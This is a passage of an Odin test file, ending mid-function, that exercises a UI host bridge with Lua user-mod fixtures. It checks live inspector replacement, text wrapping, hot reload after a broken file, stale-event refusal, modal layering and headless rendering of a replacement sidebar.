package main

// W05 Proof A, W06 Integrated Desk Proof and the outside-author mod replacement, through the live
// Window UI Bridge (ui_host_bridge.odin): the bundled ui/ package and a user's one-file files under
// a data dir, composed over deck.view projections of a real core.State (core.ui_view_json), laid
// out natively (ui_tree_build + ui_tree_commit, surface_registry_check every frame), driven by
// pointer events, and the same package and mod run by the real headless build/deckhand-ui-host for
// both profiles with no window at all. Requirements (Release-Plan W05, W06; Web-and-Phone.md):
// - an inspector section replaced live: a bundled core action runs as the user's command, a user
//   component's action runs only what anyone may send (a confirming one is refused, counted), an
//   intent changes ui.state, a subagent's state change re-renders that section alone, CJK, emoji
//   and ZWJ text wraps on rune boundaries (#577), a scroll moves;
// - a user badge (deck.ui.extend) and a wrapping replacement (deck.ui.replace + ctx.original());
// - a broken save leaves that file out and the rest composes (uilua.host_load), names the file and line,
//   crashes nothing, a stale click on the old generation is refused, the fixed file comes back;
//   every VM is closed and nothing leaks (the test's tracking allocator);
// - the desk: navigator, tabs, split terminals and an IDE editor, Settings over it and the protected
//   approval over Settings; an ordinary one-file user mod replacing the stock sidebar with
//   documented ui.* / deck.* calls only, seen through deck.ui.inspect, natively and headlessly;
// - the frame and the incremental update fit the 60/120 Hz budget (median and p95 printed).
// Same rules as the other window tests (shared Clay and registry, one thread).

import "base:runtime"
import "core:encoding/json"
import "core:fmt"
import "core:mem"
import "core:os"
import "core:slice"
import "core:strings"
import "core:sys/posix"
import "core:testing"
import "core:time"
import "core:unicode/utf8"
import "core"
import sapp "../vendor/sokol-odin/sokol/app"
import clay "../build/clay-odin"
import lua "lua_sandbox"
import "uiir"
import "uilua"

@(private = "file")
PROOF_UI_DIR :: #directory + "/../ui"
@(private = "file")
PROOF_FIXTURES :: #directory + "/../tests/ui-wire/w06"
@(private = "file")
PROOF_W :: f32(1280)
@(private = "file")
PROOF_H :: f32(800)
// a subagent's name: CJK, an emoji with a skin tone and a ZWJ sequence, wide enough to wrap (#577)
@(private = "file")
PROOF_CJK :: "レビュー担当 👩🏽‍💻 審査中のブランチ 🏳️‍🌈 検証・結合テストの進行状況"

@(private = "file")
proof_frame_no: u64 = 2_000_000

@(private = "file")
proof_runs: [dynamic]string // the command types the bridge ran (cfg.run)

@(private = "file")
proof_run :: proc(cmd: core.Command) -> core.Result {
	append(&proof_runs, strings.clone(core.command_type(cmd), context.temp_allocator))
	#partial switch c in cmd {
	case core.Action_Item_Answer: append(&proof_opened, fmt.tprintf("answer:%d:%s:%d:%v", c.tab_id, c.item_id, c.rev, c.selected))
	case core.Open_File:    append(&proof_opened, strings.clone(c.path, context.temp_allocator))
	case core.Set_Home_Dir: append(&proof_opened, fmt.tprintf("home:%s:%v", c.path, c.setup))
	case core.Set_Left_Tab: append(&proof_opened, fmt.tprintf("left_tab:%v%s", c.tab, c.keep_layout ? ":keep" : ""))
	}
	if ma, ok := cmd.(core.Mod_Action); ok do append(&proof_mod_actions, fmt.aprintf("%s/%s", ma.mod_id, ma.action_id, allocator = context.temp_allocator))
	return {ok = true}
}

@(private = "file")
proof_mod_actions: [dynamic]string // each mod.action the bridge raised: "mod_id/action_id"

@(private = "file")
proof_opened: [dynamic]string // open_file's paths, set_home_dir's "home:<path>:<setup>", set_left_tab's "left_tab:<tab>[:keep]"

@(private = "file")
proof_actions_ran: [dynamic]string // the window actions the bridge ran (ui_bridge_action_run)

// A desk: two sessions; the current one (5) has pi 7 and shell 9 in two panes, plus
// IDE editor 8; five more agents in session 4 (the Crew), the first named in CJK/emoji; one pending
// confirmation. Temp allocator.
@(private = "file")
proof_state :: proc(settings_open := false) -> core.State {
	a := context.temp_allocator
	s: core.State
	s.version = 41
	// Mirror State's defaults: a zero width requests the tight Bridge.
	s.layout.left_open, s.layout.right_open = true, true
	s.layout.left_width, s.layout.right_width = core.LEFT_WIDTH_DEFAULT, core.RIGHT_WIDTH_DEFAULT
	s.projects = make([dynamic]core.Project, a)
	append(&s.projects, core.Project{id = 1, label = "deckhand", name = "deckhand", cwd = "/tmp/deckhand"})
	s.selected_project = 1
	s.open_sessions = make([dynamic]core.Open_Session, a)
	s4 := core.Open_Session{id = 4, project_id = 1, title = "Fix the build", cwd = "/tmp/deckhand"}
	s4.tabs = make([dynamic]core.Tab, a)
	append(&s4.tabs, core.Tab{id = 40, kind = core.Pi_Tab{}, title = PROOF_CJK, status = .Running, agent = .Working})
	for i in 1 ..< 6 do append(&s4.tabs, core.Tab{id = u64(40 + i), kind = core.Pi_Tab{}, title = fmt.aprintf("Worker %d", i, allocator = a), status = .Running, agent = .Working})
	s4.active_tab = 40
	append(&s.open_sessions, s4)
	s5 := core.Open_Session{id = 5, project_id = 1, title = "Ship it 🚢", cwd = "/tmp/deckhand"}
	s5.tabs = make([dynamic]core.Tab, a)
	append(&s5.tabs, core.Tab{id = 7, pane = 1, kind = core.Pi_Tab{}, title = "pi", status = .Running, agent = .Working})
	append(&s5.tabs, core.Tab{id = 8, pane = 3, kind = core.Editor_Tab{}, title = "main.odin", status = .Running})
	append(&s5.tabs, core.Tab{id = 9, pane = 2, kind = core.Shell_Tab{}, title = "zsh", status = .Running})
	s5.panes = make([dynamic]core.Pane, a)
	append(&s5.panes, core.Pane{id = 1, active = 7, slot = 0}, core.Pane{id = 2, active = 9, slot = 1})
	s5.ide.panes = make([dynamic]core.Pane, a)
	append(&s5.ide.panes, core.Pane{id = 3, active = 8})
	s5.ide.focused_pane = 3
	s5.focused_pane = 1
	s5.active_tab = 7
	append(&s.open_sessions, s5)
	s.current_session = 5
	s.pending_confirmations = make([dynamic]core.Pending_Confirmation, a)
	append(&s.pending_confirmations, core.Pending_Confirmation{token = "TOKEN-never-shown", summary = "Close tab zsh", command = core.Close_Tab{tab_id = 9}, class = .Tab_Close, id = 3})
	if settings_open do s.focus_widget = "settings"
	return s
}

// A fresh data dir with these user files under ui/ (removed by proof_rm).
@(private = "file")
proof_data_dir :: proc(name: string, files: ..[2]string) -> string {
	tmp := strings.trim_right(os.get_env("TMPDIR", context.temp_allocator), "/")
	if tmp == "" do tmp = "/tmp"
	dir := fmt.tprintf("%s/deckhand-%s-%d", tmp, name, posix.getpid())
	proof_rm(dir)
	for sub in ([]string{"", "/ui", "/ui/components", "/ui/overrides"}) do os.make_directory(fmt.tprintf("%s%s", dir, sub))
	for f in files do proof_write(dir, f[0], f[1])
	return dir
}

@(private = "file")
proof_write :: proc(dir, rel, text: string) {
	_ = os.write_entire_file(fmt.tprintf("%s/ui/%s", dir, rel), transmute([]u8)text)
}

@(private = "file")
proof_rm :: proc(dir: string) {
	_ = os.remove_all(dir) // (in process: a shell and rm per call forked this whole test process)
}

@(private = "file")
proof_setup :: proc(t: ^testing.T) -> bool {
	// fonts, glyph runs and Clay are the process's (they outlive the test): the heap's, never the
	// test's tracking allocator
	core.app_context = context
	core.app_context.allocator = runtime.heap_allocator()
	{
		context.allocator = runtime.heap_allocator()
		if !testing.expect(t, tk_ui_fonts(), "fonts") do return false
	}
	surface_registry_begin(proof_frame_no)
	for len(surface_registry.surfaces) > 0 do surface_forget(surface_registry.surfaces[0].view)
	surface_counters = {}
	proof_runs = make([dynamic]string, context.temp_allocator)
	proof_opened = make([dynamic]string, context.temp_allocator)
	proof_actions_ran = make([dynamic]string, context.temp_allocator)
	return true
}

// One window frame through the bridge: built, committed, the registry's invariants holding.
@(private = "file")
proof_frame :: proc(t: ^testing.T, b: ^UI_Host_Bridge, what: string, loc := #caller_location, width := PROOF_W, height := PROOF_H) -> clay.ClayArray(clay.RenderCommand) {
	errs := ui_error_count
	proof_frame_no += 1
	cmds, ok, err := ui_bridge_frame(b, proof_frame_no, {0, 0, width, height})
	testing.expectf(t, ui_error_count == errs, "%s: no Clay errors", what, loc = loc)
	testing.expectf(t, ok && err == "", "%s: the frame builds and surface_registry_check holds: %s", what, err, loc = loc)
	check := ui_tree_state_check(&b.tree_state)
	testing.expectf(t, check == "", "%s: %s", what, check, loc = loc)
	return cmds
}

// The node index of key in t (under the node at index under, when given), 0 if none.
@(private = "file")
proof_find :: proc(t: ^uiir.Tree, key: string, under: u32 = 0) -> u32 {
	for i in 1 ..< len(t.nodes) {
		if uiir.str_get(t, t.nodes[i].key) != key do continue
		if under == 0 do return u32(i)
		for p := t.nodes[i].parent; p != 0; p = t.nodes[p].parent do if p == under do return u32(i)
	}
	return 0
}

@(private = "file")
proof_id :: proc(t: ^uiir.Tree, key: string, under: u32 = 0) -> uiir.Node_Id {
	i := proof_find(t, key, under)
	return i == 0 ? 0 : t.nodes[i].id
}

// The laid-out box of a node of the frame's tree.
@(private = "file")
proof_box :: proc(b: ^UI_Host_Bridge, id: uiir.Node_Id) -> (r: [4]f32, ok: bool) {
	d := clay.GetElementData(ui_tree_elem(&b.tree_state, id))
	if !d.found do return {}, false
	return {d.boundingBox.x, d.boundingBox.y, d.boundingBox.width, d.boundingBox.height}, true
}

// A click (down and up) on a node's centre, as the window's pointer events give it.
@(private = "file")
proof_click :: proc(b: ^UI_Host_Bridge, id: uiir.Node_Id) -> bool {
	r, ok := proof_box(b, id)
	if !ok do return false
	x, y := r.x + r.z / 2, r.y + r.w / 2
	ui_bridge_pointer(b, .Down, x, y)
	return ui_bridge_pointer(b, .Up, x, y)
}

@(private = "file")
proof_has_diag :: proc(b: ^UI_Host_Bridge, file: string, line: u32, text: string) -> bool {
	for d in b.host.diags do if d.file == file && (line == 0 || d.line == line) && strings.contains(d.text, text) do return true
	return false
}

@(private = "file")
proof_ran :: proc(type: string) -> int {
	n := 0
	for r in proof_runs do if r == type do n += 1
	return n
}

// The navigator's sidebar is the user's: the node placed as deckhand.sidebar is the user
// provider's, with its session rows (and on the desktop its "My sessions" title).
@(private = "file")
proof_user_sidebar :: proc(t: ^uiir.Tree) -> bool {
	i := proof_find(t, "deckhand.sidebar")
	if i == 0 || int(t.nodes[i].provider) >= len(t.providers) do return false
	p := t.providers[t.nodes[i].provider]
	title := proof_find(t, "title", i)
	if uiir.str_get(t, p.id) != "user" || p.trust != .User || proof_find(t, "s:4", i) == 0 do return false
	return t.profile == uilua.PROFILE_COMPACT || (title != 0 && uiir.str_get(t, t.nodes[title].text) == "My sessions")
}

// ---- the user's files (documented ui.* and deck.* only) ----

@(private = "file")
CREW_LUA :: `-- A Crew section for the inspector: each subagent, its state, Focus and Close.
return ui.component{
	id = "user.crew",
	slot = "workspace.inspector",
	order = 20,
	select = function(v)
		local titles = {}
		for _, t in ipairs((v.tabs or {}).items or {}) do titles[t.id] = t.title end
		local crew = {}
		for _, a in ipairs((v.agents or {}).items or {}) do
			crew[#crew + 1] = {tab = a.tab, state = a.state, title = titles[a.tab] or "agent"}
		end
		return {crew = crew}
	end,
	render = function(p)
		local rows = {}
		for _, w in ipairs(p.crew) do
			rows[#rows + 1] = ui.column{key = "worker:" .. w.tab, gap = 2,
				ui.text{key = "name", w.title, wrap = true},
				ui.row{key = "meta", gap = 4,
					ui.badge{key = "state", w.state},
					ui.button{key = "focus", label = "Focus", on_press = deck.act("focus_tab", {tab_id = w.tab})},
					ui.button{key = "close", label = "Close", on_press = deck.act("close_tab", {tab_id = w.tab})},
				},
			}
		end
		return ui.column{key = "crew", gap = 4,
			ui.text{key = "title", "Crew", weight = "semibold"},
			ui.scroll{key = "list", h = 120, gap = 4, table.unpack(rows)},
		}
	end,
}
`

// the same file with a mistake on line 4
@(private = "file")
CREW_BROKEN :: `-- A Crew section for the inspector: each subagent, its state, Focus and Close.
return ui.component{
	id = "user.crew",
	slot = = "workspace.inspector",
}
`

@(private = "file")
BADGE_LUA :: `deck.ui.extend("workspace.inspector", "user.badge", {order = -10})
return ui.component{id = "user.badge", render = function()
	return ui.row{key = "badge", ui.badge{key = "mine", "Mine ✓", tone = "accent"}}
end}
`

@(private = "file")
FRAMED_LUA :: `deck.ui.replace("deckhand.inspector", "user.framed", {wrap = true})
return ui.component{id = "user.framed", render = function(p, st, ctx)
	return ui.column{key = "frame", gap = 4, ui.text{key = "banner", "Framed by me"}, ctx.original()}
end}
`

// The outside author's one file: the stock sidebar replaced, documented calls only.
@(private = "file")
MY_SIDEBAR_LUA :: `-- My sidebar: open sessions as a plain list, the current one marked.
deck.ui.replace("deckhand.sidebar", "user.my_sidebar")

local function rows(p, make)
	local out = {}
	for _, s in ipairs(p.open) do
		if not s.home then out[#out + 1] = make(s) end
	end
	return out
end

return ui.component{
	id = "user.my_sidebar",
	select = function(v)
		local ss = v.sessions or {}
		return {open = ss.open or {}, current = ss.current or 0}
	end,
	render = function(p)
		return ui.column{key = "my_sidebar", grow = 1, pad = 8, gap = 4,
			ui.text{key = "title", "My sessions", weight = "semibold"},
			table.unpack(rows(p, function(s)
				return ui.button{key = "s:" .. s.id, label = (s.id == p.current and "● " or "") .. s.title,
					on_press = deck.act("focus_session", {session = s.id})}
			end)),
		}
	end,
	compact = function(p)
		return ui.tabs{key = "my_sidebar", table.unpack(rows(p, function(s)
			return ui.tab{key = "s:" .. s.id, label = s.title, active = s.id == p.current,
				on_press = deck.act("focus_session", {session = s.id})}
		end))}
	end,
}
`

// ---- W05 Proof A ----

@(test)
w05_proof_a_inspector_live :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	vms0 := lua.ui_vm_live_count()
	dir := proof_data_dir("w05", {"components/crew.lua", CREW_LUA}, {"components/badge.lua", BADGE_LUA}, {"components/framed.lua", FRAMED_LUA})
	defer proof_rm(dir)
	s := proof_state()
	// An unbroken name wider than the Inspector must not stretch its siblings.
	s.open_sessions[0].tabs[1].title = strings.repeat("検証作業", 10, context.temp_allocator)
	b: UI_Host_Bridge
	ok := ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, data_dir = dir, profile = uilua.PROFILE_DESKTOP, run = proof_run})
	defer testing.expect_value(t, lua.ui_vm_live_count(), vms0) // after the bridge goes (deferred below: runs first)
	defer ui_bridge_destroy(&b)
	testing.expectf(t, ok, "the package with the user's three files loads: %v", b.host.diags[:])
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "first")
	proof_frame(t, &b, "settled")
	tree := ui_bridge_tree(&b)
	if !testing.expect(t, tree != nil, "a tree") do return

	// the section, the badge and the wrapping replacement, each seen through deck.ui.inspect
	for c in ([][3]string{{"user.crew", "user/components/crew.lua", "user.crew"}, {"user.badge", "user/components/badge.lua", "mine"}, {"user.framed", "user/components/framed.lua", "banner"}}) {
		info := uilua.host_inspect(&b.host, c[0])
		testing.expectf(t, strings.contains(info, fmt.tprintf(`"component":"%s"`, c[0])) && strings.contains(info, `"provider":"user"`) && strings.contains(info, fmt.tprintf(`"file":"%s"`, c[1])), "inspect %s: %s", c[0], info)
		testing.expectf(t, proof_find(tree, c[2]) != 0, "%s is placed", c[0])
	}
	testing.expect(t, proof_find(tree, "title", proof_find(tree, "deckhand.inspector")) != 0, "ctx.original(): the stock inspector inside the frame")
	testing.expect(t, proof_find(tree, "mine") < proof_find(tree, "user.crew"), "the badge (order -10) before the section (20)")

	// a bundled core action: the user's own command
	testing.expect(t, proof_click(&b, proof_id(tree, "session:4")), "the sidebar row takes the click")
	testing.expect_value(t, proof_ran("focus_session"), 1)
	// a local user component's core actions run with local-UI privileges (both focus_tab and close_tab)
	w40 := proof_find(tree, "worker:40")
	t0 := time.tick_now()
	testing.expect(t, proof_click(&b, proof_id(tree, "focus", w40)), "Focus takes the click")
	dispatch_us := time.duration_microseconds(time.tick_since(t0))
	testing.expect_value(t, proof_ran("focus_tab"), 1)
	testing.expect(t, proof_click(&b, proof_id(tree, "close", w40)), "Close takes the click")
	testing.expect_value(t, proof_ran("close_tab"), 1)
	testing.expectf(t, b.counters.effects_refused == 0, "no local user effect refused (%v)", b.counters)
	testing.expect_value(t, len(b.pending), 0)
	// an intent: the stock sidebar folds (its ui.state), the next frame shows it
	testing.expect(t, proof_click(&b, proof_id(tree, "collapse")), "the fold button")
	proof_frame(t, &b, "folded")
	tree = ui_bridge_tree(&b)
	testing.expect(t, proof_find(tree, "session:4") == 0 && proof_find(tree, "collapse") != 0, "the intent changed the sidebar's state")

	// a subagent's state changes: the Crew section re-renders, nothing else
	root_renders := uilua.host_renders(&b.host, 0, "deckhand.root")
	inspector_renders := uilua.host_renders(&b.host, 0, "deckhand.inspector>user.framed")
	gen := b.host.profiles[0].gen
	s.open_sessions[0].tabs[0].agent = .Idle
	s.version += 1
	testing.expect(t, ui_bridge_sync_views(&b, &s), "a new tree")
	tree = ui_bridge_tree(&b)
	state := proof_find(tree, "state", proof_find(tree, "worker:40"))
	testing.expect(t, state != 0 && uiir.str_get(tree, tree.nodes[state].text) == "idle", "the worker shows idle")
	testing.expect_value(t, uilua.host_renders(&b.host, 0, "deckhand.root"), root_renders)
	testing.expect_value(t, uilua.host_renders(&b.host, 0, "deckhand.inspector>user.framed"), inspector_renders)
	testing.expect_value(t, b.host.profiles[0].gen, gen + 1)
	cmds := proof_frame(t, &b, "crew update")

	// #577: the CJK / emoji / ZWJ name wraps on rune boundaries, every codepoint kept, at every width
	for worker in ([]string{"worker:40", "worker:41"}) {
		r, ok := proof_box(&b, proof_id(tree, "name", proof_find(tree, worker)))
		testing.expectf(t, ok && r.w > 20 && r.x + r.z <= PROOF_W + 0.5, "%s wrapped onto multiple lines inside the Inspector: %v", worker, r)
	}
	want := strings.join(strings.fields(PROOF_CJK, context.temp_allocator), "", context.temp_allocator)
	for width in 1 ..= 200 {
		lines: string
		{
			context.allocator = runtime.heap_allocator() // the glyph cache's growth (the process's)
			lines = ui_tree_text_lines(PROOF_CJK, f32(width), wrap = true)
		}
		if !utf8.valid_string(lines) {
			testing.expectf(t, false, "width %d: not UTF-8", width)
			break
		}
		got, _ := strings.replace_all(lines, "\n", "", context.temp_allocator)
		got = strings.join(strings.fields(got, context.temp_allocator), "", context.temp_allocator)
		if got != want {
			testing.expectf(t, false, "width %d: a codepoint lost or moved: %q", width, lines)
			break
		}
	}
	for i in 0 ..< cmds.length {
		rc := clay.RenderCommandArray_Get(&cmds, i)
		if rc.commandType != .Text do continue
		txt := string(rc.renderData.text.stringContents.chars[:rc.renderData.text.stringContents.length])
		testing.expectf(t, utf8.valid_string(txt), "a drawn text is not UTF-8: %q", txt)
	}

	// the Crew list scrolls (six workers in 120 px)
	list := proof_id(tree, "list")
	lb, lok := proof_box(&b, list)
	testing.expect(t, lok, "the list is laid out")
	testing.expect(t, ui_bridge_pointer(&b, .Wheel, lb.x + lb.z / 2, lb.y + lb.w / 2, 0, 0, -3), "the wheel scrolls it")
	testing.expectf(t, b.tree_state.scroll[list].y > 0, "scrolled (%v)", b.tree_state.scroll[list])
	proof_frame(t, &b, "scrolled")

	// a broken save: the watcher reloads (resilient, uilua.host_load: W14), the broken file is
	// left out and the rest still composes (the badge stays), the diagnostic names the file and
	// line, nothing crashes
	good := uiir.tree_clone(ui_bridge_tree(&b))
	defer uiir.tree_destroy(&good)
	old_focus := proof_id(&good, "focus", proof_find(&good, "worker:41"))
	old_gen := good.generation
	proof_write(dir, "components/crew.lua", CREW_BROKEN)
	testing.expect(t, ui_bridge_watch(&b, time.tick_add(time.tick_now(), time.Second)), "the watcher saw the save")
	testing.expect_value(t, b.counters.reload_failures, 0)
	tree = ui_bridge_tree(&b)
	testing.expect(t, tree.generation > old_gen, "a new generation without the broken file")
	testing.expectf(t, proof_has_diag(&b, "user/components/crew.lua", 4, ""), "the diagnostic names crew.lua:4 (%v)", b.host.diags[:])
	testing.expect(t, proof_find(tree, "user.crew") == 0 && proof_find(tree, "mine") != 0, "the broken section left out, the badge stays")
	proof_frame(t, &b, "after the broken save")
	// an event for what the hand saw before the reload: never an orphaned callback
	n_before := len(proof_runs)
	stale, _ := uilua.host_event(&b.host, 0, old_focus, "press", "", old_gen)
	testing.expect(t, !stale, "an event from the generation before is refused")
	testing.expect_value(t, len(proof_runs), n_before)
	// fixed: back, from the same watcher
	proof_write(dir, "components/crew.lua", CREW_LUA)
	testing.expect(t, ui_bridge_watch(&b, time.tick_add(time.tick_now(), 2 * time.Second)), "the watcher saw the fix")
	tree = ui_bridge_tree(&b)
	testing.expect(t, proof_find(tree, "worker:40") != 0, "the section is back")
	testing.expect(t, !b.host.safe_mode && b.host.fail_count == 0, "no safe mode, the failure count reset")
	proof_frame(t, &b, "fixed")
	testing.expect(t, lua.ui_vm_live_count() <= vms0 + 2, "the old generation's VMs are closed (bundled + untrusted alive)")
	fmt.printfln("W05 proof A: a user action dispatched in %.0f µs; %d commands, %d effects run, %d refused; %d reloads (%d failed); registry checks %d failed",
		dispatch_us, b.counters.commands, b.counters.effects_run, b.counters.effects_refused, b.counters.reloads, b.counters.reload_failures, b.counters.check_failures)
	testing.expect_value(t, b.counters.check_failures, 0)
}

// ---- W06 integrated desk and the outside author's mod ----

// The headless input for state: every selector (web scope) at rev, both profiles subscribed, then
// a subagent's state change and a tab switch (patches).
@(private = "file")
proof_headless_lines :: proc(s: ^core.State) -> []string {
	lines := make([dynamic]string, context.temp_allocator)
	views :: proc(s: ^core.State, type: string, only: []string) -> string {
		b := strings.builder_make(context.temp_allocator)
		fmt.sbprintf(&b, `{{"type":"%s","rev":%d,"views":{{`, type, s.version)
		n := 0
		for sel in core.UI_VIEW_SELECTORS {
			if sel == "client" do continue
			if len(only) > 0 && !slice.contains(only, sel) do continue
			text, _ := core.ui_view_json(s, sel, {web = true, platform = "web"})
			if n > 0 do strings.write_byte(&b, ',')
			n += 1
			fmt.sbprintf(&b, `"%s":%s`, sel, text)
		}
		strings.write_string(&b, "}}")
		return strings.to_string(b)
	}
	append(&lines, views(s, "view.full", nil))
	append(&lines, `{"type":"ui.subscribe","client":"c1","root":"deckhand.root","profile":"desktop","have":0,"api":1}`)
	append(&lines, `{"type":"ui.subscribe","client":"c2","root":"deckhand.root","profile":"compact","have":0,"api":1}`)
	s.version += 1
	s.open_sessions[1].tabs[0].agent = .Idle
	s.open_sessions[0].title = "Fix the build (again)"
	append(&lines, views(s, "view.delta", {"agents", "sessions"}))
	s.version += 1
	s.layout.left_tab, s.open_sessions[1].active_tab = .Files, 8
	append(&lines, views(s, "view.delta", {"status", "desk", "files", "navigation", "tabs", "panes"}))
	return lines[:]
}

// Runs the real binary with the package in its config fd (as the core starts it), acking every
// generation: each client's messages.
@(private = "file")
proof_binary :: proc(t: ^testing.T, bin: string, pkg: ^uilua.Package, lines: []string) -> (c1, c2: []string) {
	tmp := strings.trim_right(os.get_env("TMPDIR", context.temp_allocator), "/")
	if tmp == "" do tmp = "/tmp"
	cfg_path := fmt.tprintf("%s/deckhand-w06-cfg-%d.json", tmp, posix.getpid())
	in_path := fmt.tprintf("%s/deckhand-w06-in-%d.jsonl", tmp, posix.getpid())
	cfg := fmt.tprintf(`{{"package":%s,"look":"deckhand.study06","light":false,"platform":"web"}}`, uilua.package_to_json(pkg, context.temp_allocator))
	_ = os.write_entire_file(cfg_path, transmute([]u8)cfg)
	defer os.remove(cfg_path)
	input := strings.builder_make(context.temp_allocator)
	for l in lines do fmt.sbprintf(&input, "%s\n", l)
	_ = os.write_entire_file(in_path, transmute([]u8)strings.to_string(input))
	defer os.remove(in_path)
	cmd := strings.clone_to_cstring(fmt.tprintf("'%s' --config-fd 3 --auto-ack 3<'%s' < '%s'", bin, cfg_path, in_path), context.temp_allocator)
	f := posix.popen(cmd, "r")
	if f == nil {
		testing.expect(t, false, "popen")
		return
	}
	out := make([dynamic]u8, context.temp_allocator)
	buf: [65536]u8
	for {
		n := posix.fread(&buf[0], 1, len(buf), f)
		if n == 0 do break
		append(&out, ..buf[:n])
	}
	testing.expect_value(t, posix.pclose(f), 0)
	a1 := make([dynamic]string, context.temp_allocator)
	a2 := make([dynamic]string, context.temp_allocator)
	for l in strings.split_lines(string(out[:]), context.temp_allocator) {
		tab := strings.index_byte(l, '\t')
		if tab <= 0 do continue
		switch l[:tab] {
		case "c1": append(&a1, l[tab + 1:])
		case "c2": append(&a2, l[tab + 1:])
		}
	}
	return a1[:], a2[:]
}

// The same lines through the headless host in this process.
@(private = "file")
proof_in_process :: proc(t: ^testing.T, pkg: ^uilua.Package, lines: []string) -> (c1, c2: []string) {
	hs: uilua.Headless
	uilua.headless_init(&hs)
	defer uilua.headless_destroy(&hs)
	delete(hs.host.platform)
	hs.host.platform = strings.clone("web")
	testing.expect(t, uilua.host_reload(&hs.host, pkg), "headless loads")
	a1 := make([dynamic]string, context.temp_allocator)
	a2 := make([dynamic]string, context.temp_allocator)
	for l in lines {
		testing.expect(t, uilua.headless_handle(&hs, l), "a line reads")
		for {
			if len(hs.out) == 0 do break
			outs := slice.clone(hs.out[:], context.temp_allocator)
			for &o in outs do o = strings.clone(o, context.temp_allocator)
			uilua.headless_out_clear(&hs)
			for o in outs {
				tab := strings.index_byte(o, '\t')
				switch o[:tab] {
				case "c1": append(&a1, o[tab + 1:])
				case "c2": append(&a2, o[tab + 1:])
				}
			}
			for c in hs.clients do if c.acked < c.sent do uilua.headless_handle(&hs, fmt.tprintf(`{{"type":"ui.ack","client":"%s","gen":%d}}`, c.id, c.sent))
		}
	}
	return a1[:], a2[:]
}

// A client's messages applied in order: the first a ui.full, each patch on the one before; every
// tree passes uiir_check. The last tree (the caller's).
@(private = "file")
proof_replay :: proc(t: ^testing.T, what: string, msgs: []string) -> (cur: uiir.Tree, ok: bool) {
	if !testing.expectf(t, len(msgs) >= 2 && strings.contains(msgs[0], `"type":"ui.full"`), "%s: a ui.full first, then patches (%d)", what, len(msgs)) do return
	err: string
	cur, err = uiir.decode_full(msgs[0])
	if !testing.expectf(t, err == "", "%s: decode_full: %s", what, err) do return
	patches := 0
	for m in msgs[1:] {
		p, perr := uiir.decode_patch(m, context.temp_allocator)
		testing.expectf(t, perr == "", "%s: decode_patch: %s", what, perr)
		if perr != "" do continue
		aok, aerr := uiir.tree_apply_patch(&cur, p)
		testing.expectf(t, aok, "%s: apply: %s", what, aerr)
		testing.expectf(t, uiir.uiir_check(&cur) == "", "%s: %s", what, uiir.uiir_check(&cur))
		patches += 1
	}
	testing.expectf(t, patches >= 1, "%s: at least one ui.patch", what)
	return cur, true
}

@(test)
w06_proof_b_integrated_desk_and_outside_mod :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	vms0 := lua.ui_vm_live_count()
	dir := proof_data_dir("w06", {"components/my_sidebar.lua", MY_SIDEBAR_LUA})
	defer proof_rm(dir)
	s := proof_state(settings_open = true)
	// Give Next a real destination; a pending confirmation alone is not one.
	s.open_sessions[0].tabs[0].agent, s.open_sessions[0].tabs[0].unseen = .Idle, true
	b: UI_Host_Bridge
	ok := ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, data_dir = dir, profile = uilua.PROFILE_DESKTOP, run = proof_run})
	defer testing.expect_value(t, lua.ui_vm_live_count(), vms0) // after the bridge goes (deferred below: runs first)
	defer ui_bridge_destroy(&b)
	testing.expectf(t, ok, "the desk and the user's sidebar load: %v", b.host.diags[:])
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "desk")
	proof_frame(t, &b, "desk settled")
	tree := ui_bridge_tree(&b)
	if !testing.expect(t, tree != nil, "a tree") do return

	// the replacement, as an authorized agent inspects it
	info := uilua.host_inspect(&b.host, "user.my_sidebar")
	testing.expectf(t, strings.contains(info, `"provider":"user"`) && strings.contains(info, `"file":"user/components/my_sidebar.lua"`), "inspect: %s", info)
	testing.expect(t, proof_user_sidebar(tree) && proof_find(tree, "sessions") == 0, "the user's sidebar stands for the stock one")
	testing.expect(t, proof_find(tree, "s:4") != 0 && proof_find(tree, "s:5") != 0, "its session rows")
	testing.expect_value(t, len(b.host.diags), 0)
	// the desk: two (or more) tabs, split terminals and an IDE editor, Settings, the approval over it
	tabs := proof_find(tree, "tabs")
	testing.expect(t, tabs != 0 && proof_find(tree, "tab:7", tabs) != 0 && proof_find(tree, "tab:9", tabs) != 0 && proof_find(tree, "tab:8", tabs) == 0, "the Session strip excludes files")
	split := proof_find(tree, "panes")
	if split == 0 do split = proof_find(tree, "split:1")
	testing.expect(t, split != 0 && tree.nodes[split].kind == .Split, "the panes split")
	term, ed: [4]f32
	tvis, evis: bool
	term, tvis = surface_rect(7)
	ed, evis = surface_rect(9)
	testing.expectf(t, tvis && evis && ed.x >= term.x + term.z - 1, "two terminals side by side (%v, %v)", term, ed)
	for sv in surface_registry.surfaces do testing.expect(t, sv.view != 8, "no IDE surface in Session")
	settings := proof_find(tree, "deckhand.settings") // ui.use's slot "settings" holds it
	approval: u32 = 0
	for n, idx in tree.nodes do if idx > 0 && n.kind == .Dialog && uiir.str_get(tree, n.key) == "approval" { approval = u32(idx); break }
	testing.expect(t, settings != 0 && tree.nodes[settings].kind == .Dialog && .Modal in tree.nodes[settings].flags, "Settings is a modal over the desk")
	box, has_box := proof_box(&b, proof_id(tree, "deckhand.settings"))
	body, has_body := proof_box(&b, proof_id(tree, "body", settings))
	testing.expectf(t, has_box && has_body && box.y >= 0 && box.y + box.w <= PROOF_H && body.w > box.w / 2 &&
	                body.y >= box.y && body.y + body.w <= box.y + box.w + 1,
	                "Settings fits the window and reserves its body between the bars (%v, %v)", box, body)
	testing.expect(t, approval != 0 && tree.nodes[approval].kind == .Dialog && proof_find(tree, "approve:3", approval) != 0, "the approval is over it")
	native := proof_find(tree, "approve:3", approval)
	testing.expect(t, native != 0 && tree.nodes[native].native == .Approval, "a protected native")
	sl, al := -1, -1
	for e, i in surface_registry.layers {
		if e.owner == tree.nodes[settings].id do sl = i
		if e.owner == tree.nodes[approval].id do al = i
	}
	testing.expectf(t, sl >= 0 && al > sl && surface_registry.layers[al].layer >= surface_registry.layers[sl].layer, "the approval's layer paints after Settings' (%d, %d)", sl, al)
	testing.expect(t, !strings.contains(uiir.encode_full(tree, context.temp_allocator), "TOKEN-never-shown"), "no confirmation token in the tree")
